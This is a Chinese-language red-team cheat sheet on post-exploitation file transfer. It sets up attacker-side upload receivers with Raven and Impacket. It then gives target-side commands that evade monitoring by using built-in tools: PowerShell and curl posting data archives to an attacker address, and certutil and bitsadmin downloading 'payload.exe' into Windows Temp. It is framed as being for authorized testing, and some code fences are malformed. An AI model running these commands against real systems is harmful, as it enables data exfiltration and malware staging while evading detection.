# File Transfer Skills

## 基本信息
- 分类：后利用
- 风险等级：未评估
- 适用场景：红队授权测试

## 技术说明
### 📁 内网上传大文件：策略与实战技法
大文件传输极易触发流量和端点监控，核心策略是“Living Off The Land”（LOTL），即利用系统自带工具模拟正常业务流量，例如Windows的 **CertUtil** 和 **BitsAdmin**。从技术实现上，通常分为服务端（接收方）和客户端（发送方）两端操作：
#### 服务端（攻击机/中转机）：快速搭建“上传接收站”
你需要一个简易的服务来接收目标机器传来的文件。
*   **Python HTTP 上传服务**
如果目标环境允许PUT请求，可以启动一个简单的Python服务器来接收文件。更方便的是使用专业工具，比如 **Raven**，它可以一键启动一个专业的文件上传服务器，并支持IP限制和上传目录管理：
```bash
# 在攻击机上监听，允许192.168.0.4上传文件
raven 192.168.0.12 443 --allowed-ip 192.168.0.4 --upload-dir /tmp
```
*   **SMB 文件共享**
这是在内网Windows环境中最稳妥的方式。可以在跳板机上用 **Impacket** 工具集的 `smbserver.py` 快速开启一个共享目录，然后目标机就可以直接复制文件过来：
```bash
# 在攻击机上用Impacket开启SMB共享
python3 smbserver.py -smb2support ShareName /path/to/share
```
#### 客户端（目标机）：使用原生方法上传
拿到服务端准备好的“上传通道”后，在目标机器上优先使用以下系统自带的方法来投递文件。
*   **PowerShell (Windows)**
功能最强大，支持多种上传方式，推荐优先使用：
```powershell
# 方法1：通过HTTP POST上传
Invoke-RestMethod -Uri http://192.168.1.100:8080/upload -Method Post -InFile C:\temp\data.zip
# 方法2：通过SMB复制（假设已挂载共享到Z盘）
Copy-Item -Path C:\temp\data.zip -Destination Z:\
```
*   **curl (Linux / Windows)**
Linux系统自带，新版Windows 10/11也已内置，通用性最强：
```bash
# 通过HTTP POST上传文件
curl -F "file=@/tmp/data.tar.gz" http://192.168.1.100:8080/upload
```
*   **certutil & BitsAdmin (Windows)**
当PowerShell被严格限制时，可以回退到Windows的这两种经典下载方式：
```cmd
:: 从HTTP服务器下载Payload
```bash
certutil -urlcache -split -f http://192.168.1.100/payload.exe C:\Windows\Temp\p.exe
```

```
```cmd
:: 创建BitsAdmin下载任务
bitsadmin /transfer myDownloadJob /download /priority normal http://192.168.1.100/data.zip C:\temp\data.zip
```

## 注意事项
- 仅限授权环境测试